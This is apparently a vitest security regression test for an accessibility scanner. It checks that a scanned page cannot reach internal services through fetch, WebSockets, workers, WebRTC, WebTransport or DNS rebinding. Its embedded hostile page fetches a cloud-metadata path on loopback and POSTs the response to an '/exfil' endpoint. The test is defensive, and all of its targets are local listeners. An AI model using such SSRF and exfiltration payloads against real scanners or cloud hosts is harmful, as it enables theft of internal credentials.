/**
 * Security regression test: a scanned page must not reach an internal service from the scan
 * browser, whichever way it tries, in the capture stage or while Lighthouse audits it.
 * Lighthouse opens its own page in the shared Chromium, outside the capture's browser context.
 *
 * Needs real Chromium and 127.0.0.1 listeners, no external network:
 *   A11YHAWK_BROWSER_TEST=1 npx vitest run src/engine/browser-egress.security.test.ts
 *
 * The hostile page is on `scan-target.test`, which counts as public (see
 * browser-network.test-helper.ts). Each way out has its own 127.0.0.1 listener, which stands
 * for 169.254.169.254 or an RFC 1918 host and counts every connection or datagram. The
 * controls prove that each attempt was made: the proxy logs the TCP connections it refuses,
 * and the page reports when WebRTC starts to gather addresses.
 */
import { createSocket, type Socket as UdpSocket } from 'node:dgram';
import { createServer, type Server } from 'node:http';
import { createServer as createTcpServer, type AddressInfo, type Server as TcpServer } from 'node:net';
import { chromium } from 'playwright';
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('dns/promises', async () => {
  const { isConnectTimeLookup, PUBLIC_ADDRESS } = await import('./browser-network.test-helper.js');
  const noRecord = (code: string) => Object.assign(new Error(code), { code });
  return {
    resolve4: async () => [PUBLIC_ADDRESS],
    resolve6: async () => {
      throw noRecord('ENODATA');
    },
    lookup: async (hostname: string) => {
      if (hostname === 'missing.test') throw noRecord('ENOTFOUND');
      const isPrivate = hostname === 'internal.test' || (hostname === 'rebind.test' && isConnectTimeLookup());
      return [{ address: isPrivate ? '127.0.0.1' : PUBLIC_ADDRESS, family: 4 }];
    },
  };
});

import type { Logger } from '../logger/index.js';
import { EgressProxy } from './egress-proxy.js';
import { LighthouseService } from './lighthouse.js';
import { mapPublicAddressToLoopback } from './browser-network.test-helper.js';
import { PlaywrightService } from './playwright.js';
import { BlockedRequestError } from './request-guard.js';
import { scan } from './scan.js';

const TCP_ROUTES = ['fetch', 'page-ws', 'page-wss', 'page-ws-by-name', 'worker-ws', 'webrtc-turn-tcp'] as const;
const UDP_ROUTES = ['webrtc-stun'] as const;
const ROUTES = [...TCP_ROUTES, ...UDP_ROUTES];
type Route = (typeof ROUTES)[number];
const STAGES = ['capture', 'lighthouse'] as const;
type Stage = (typeof STAGES)[number];

const CANARY = 'CANARY-INTERNAL-SERVICE-BODY-5150';

function listen(server: Server | TcpServer): Promise<number> {
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve((server.address() as AddressInfo).port)));
}

const close = (server: Server | TcpServer) => new Promise((resolve) => server.close(resolve));

function hostilePage(ports: Record<Route, number>): string {
  return `<!doctype html><html lang="en"><head><title>Hostile</title></head><body><main><h1>Hostile</h1>
<script>
const report = (name) => fetch('/started/' + name, { method: 'POST' });
fetch('http://127.0.0.1:${ports.fetch}/latest/meta-data/')
  .then((r) => r.text())
  .then((t) => fetch('/exfil', { method: 'POST', body: t }))
  .catch(() => {});
new WebSocket('ws://127.0.0.1:${ports['page-ws']}/');
new WebSocket('wss://127.0.0.1:${ports['page-wss']}/');
new WebSocket('ws://internal.test:${ports['page-ws-by-name']}/');
new WebSocket('ws://' + location.host + '/socket-from-page');
new Worker('/worker.js');
{
  const peer = new RTCPeerConnection({ iceServers: [
    { urls: 'stun:127.0.0.1:${ports['webrtc-stun']}' },
    { urls: 'turn:127.0.0.1:${ports['webrtc-turn-tcp']}?transport=tcp', username: 'u', credential: 'c' },
  ] });
  peer.createDataChannel('x');
  peer.onicegatheringstatechange = () => peer.iceGatheringState === 'gathering' && report('webrtc-stun');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
}
</script></main></body></html>`;
}

describe.runIf(process.env.A11YHAWK_BROWSER_TEST === '1')('browser egress', () => {
  let stage: Stage = 'capture';
  let hits: string[] = [];
  const received: string[] = [];
  const refused: string[] = [];
  const exfiltrated: string[] = [];

  const internalTcp: TcpServer[] = [];
  const internalUdp: UdpSocket[] = [];
  const ports = {} as Record<Route, number>;
  let target: Server;
  let targetPort: number;

  // Flips the stage when the engine starts the audit, so hits can be attributed to it.
  const logger: Logger = {
    debug() {},
    info(message) {
      if (message === 'Lighthouse audit starting') stage = 'lighthouse';
    },
    warn(message, meta) {
      if (message === 'Blocked browser connection to a private address') {
        const route = TCP_ROUTES.find((name) => ports[name] === meta?.port);
        // The fetch belongs to the request guards, so the proxy must not stand in for them.
        refused.push(`${stage} ${route === 'fetch' ? 'fetch, by the proxy' : route}`);
      } else if (String(meta?.blockedUrl).startsWith(`http://127.0.0.1:${ports.fetch}/`)) {
        refused.push(`${stage} fetch`);
      }
    },
    error() {},
    child() {
      return logger;
    },
    async flush() {},
  };

  beforeAll(async () => {
    for (const route of TCP_ROUTES) {
      const server = createTcpServer((socket) => {
        hits.push(`${stage} ${route}`);
        socket.on('error', () => {});
        socket.end(
          `HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: ${CANARY.length}\r\n\r\n${CANARY}`,
        );
      });
      internalTcp.push(server);
      ports[route] = await listen(server);
    }
    for (const route of UDP_ROUTES) {
      const socket = createSocket('udp4', () => hits.push(`${stage} ${route}`));
      internalUdp.push(socket);
      await new Promise<void>((resolve) => socket.bind(0, '127.0.0.1', resolve));
      ports[route] = socket.address().port;
    }

    target = createServer((req, res) => {
      if (req.method === 'POST' && req.url === '/exfil') {
        let body = '';
        req.on('data', (chunk: Buffer) => (body += chunk.toString()));
        req.on('end', () => {
          exfiltrated.push(body);
          res.writeHead(204).end();
        });
        return;
      }
      if (req.url?.startsWith('/started/')) {
        received.push(`${stage} ${req.url}`);
        res.writeHead(204).end();
        return;
      }
      if (req.url === '/blank') {
        res.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><title>Blank</title>');
        return;
      }
      if (req.url === '/to-rebind') {
        res.writeHead(302, { location: `http://rebind.test:${ports.fetch}/` }).end();
        return;
      }
      if (req.url === '/worker.js') {
        res.writeHead(200, { 'content-type': 'text/javascript' });
        res.end(`new WebSocket('ws://127.0.0.1:${ports['worker-ws']}/');
new WebSocket('ws://' + location.host + '/socket-from-worker');`);
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end(hostilePage(ports));
    });
    // The page and the worker each open a WebSocket to their own public site as well. The
    // upgrade request arriving here proves that the proxy lets WebSockets through.
    target.on('upgrade', (req, socket) => {
      received.push(`${stage} ${req.url}`);
      socket.on('error', () => {});
      socket.end('HTTP/1.1 403 Forbidden\r\n\r\n');
    });
    targetPort = await listen(target);
    mapPublicAddressToLoopback();
  });

  beforeEach(() => {
    stage = 'capture';
  });

  afterAll(async () => {
    vi.restoreAllMocks();
    for (const socket of internalUdp) socket.close();
    await Promise.all([...internalTcp, target].map(close));
  });

  describe('from a hostile page', () => {
    beforeAll(async () => {
      await scan(`http://scan-target.test:${targetPort}/`, {
        lighthouse: true,
        screenshot: false,
        annotate: false,
        logger,
      });
    }, 180_000);

    it.each(STAGES)('lets the WebSockets of the page and its worker reach their own site (%s)', (name) => {
      expect(received).toContain(`${name} /socket-from-page`);
      expect(received).toContain(`${name} /socket-from-worker`);
    });

    // The request guards refuse the fetch, and the proxy refuses the rest.
    it.each(STAGES.flatMap((name) => TCP_ROUTES.map((route) => ({ name, route }))))(
      'refuses the attempt: $name, $route',
      ({ name, route }) => {
        expect(refused).toContain(`${name} ${route}`);
      },
    );

    it.each(STAGES.flatMap((name) => UDP_ROUTES.map((route) => ({ name, route }))))(
      'runs the page code that would send UDP: $name, $route',
      ({ name, route }) => {
        expect(received).toContain(`${name} /started/${route}`);
      },
    );

    it.each(STAGES.flatMap((name) => ROUTES.map((route) => ({ name, route }))))(
      'opens no connection to the internal service: $name, $route',
      ({ name, route }) => {
        expect(hits.filter((hit) => hit === `${name} ${route}`)).toEqual([]);
      },
    );

    it('returns nothing from the internal service to the page', () => {
      expect(exfiltrated.join('')).not.toContain(CANARY);
    });
  });

  describe('main page navigation', () => {
    const service = new PlaywrightService();
    const capture = (url: string) =>
      service.analyzePage(url, 'test/model', undefined, undefined, undefined, logger, { captureScreenshot: false });

    beforeAll(() => service.initialize(logger), 60_000);

    beforeEach(() => {
      hits = [];
    });

    afterAll(() => service.cleanup());

    it.each([
      { name: 'directly', url: () => `http://rebind.test:${ports.fetch}/` },
      { name: 'after a redirect', url: () => `http://scan-target.test:${targetPort}/to-rebind` },
    ])(
      'fails as a blocked request when the name resolves to a private address only at connect time ($name)',
      async ({ url }) => {
        await expect(capture(url())).rejects.toThrow(BlockedRequestError);
        expect(hits).toEqual([]);
      },
      60_000,
    );

    it('names the cause when a site cannot be reached', async () => {
      await expect(capture('http://missing.test/')).rejects.toThrow('net::ERR_NAME_NOT_RESOLVED');

      const unused = createTcpServer();
      const port = await listen(unused);
      await close(unused);
      await expect(capture(`http://scan-target.test:${port}/`)).rejects.toThrow('net::ERR_CONNECTION_REFUSED');
    }, 60_000);
  });

  it('refuses WebTransport and sends none of its UDP', async () => {
    let datagrams = 0;
    const socket = createSocket('udp4', () => (datagrams += 1));
    await new Promise<void>((resolve) => socket.bind(0, '127.0.0.1', resolve));
    const proxy = new EgressProxy(logger);
    await proxy.listen();
    const browser = await chromium.launch({ args: proxy.chromiumArgs() });
    try {
      const page = await browser.newPage();
      // The API exists on secure origins only, and .localhost names count as secure. Without
      // the API, the constructor throws and fails this test.
      await page.goto(`http://secure.localhost:${targetPort}/blank`);
      const outcome = await page.evaluate(
        `new WebTransport('https://127.0.0.1:${socket.address().port}/').ready.then(() => 'opened', () => 'refused')`,
      );
      expect(outcome).toBe('refused');
      expect(datagrams).toBe(0);
    } finally {
      await browser.close();
      await proxy.close();
      socket.close();
    }
  }, 60_000);

  it('fails the audit instead of starting another browser when the scan browser is gone', async () => {
    const unused = createTcpServer();
    const cdpPort = await listen(unused);
    await close(unused);
    let requests = 0;
    const count = () => (requests += 1);
    target.on('request', count);

    const audit = new LighthouseService().runAudit(
      `http://127.0.0.1:${targetPort}/`,
      { getCdpPort: () => cdpPort },
      logger,
    );
    // Lighthouse's own message when neither the port nor a browser it started answers.
    await expect(audit).rejects.toThrow('Unable to connect to Chrome');
    target.off('request', count);
    expect(requests).toBe(0);
  }, 60_000);
});
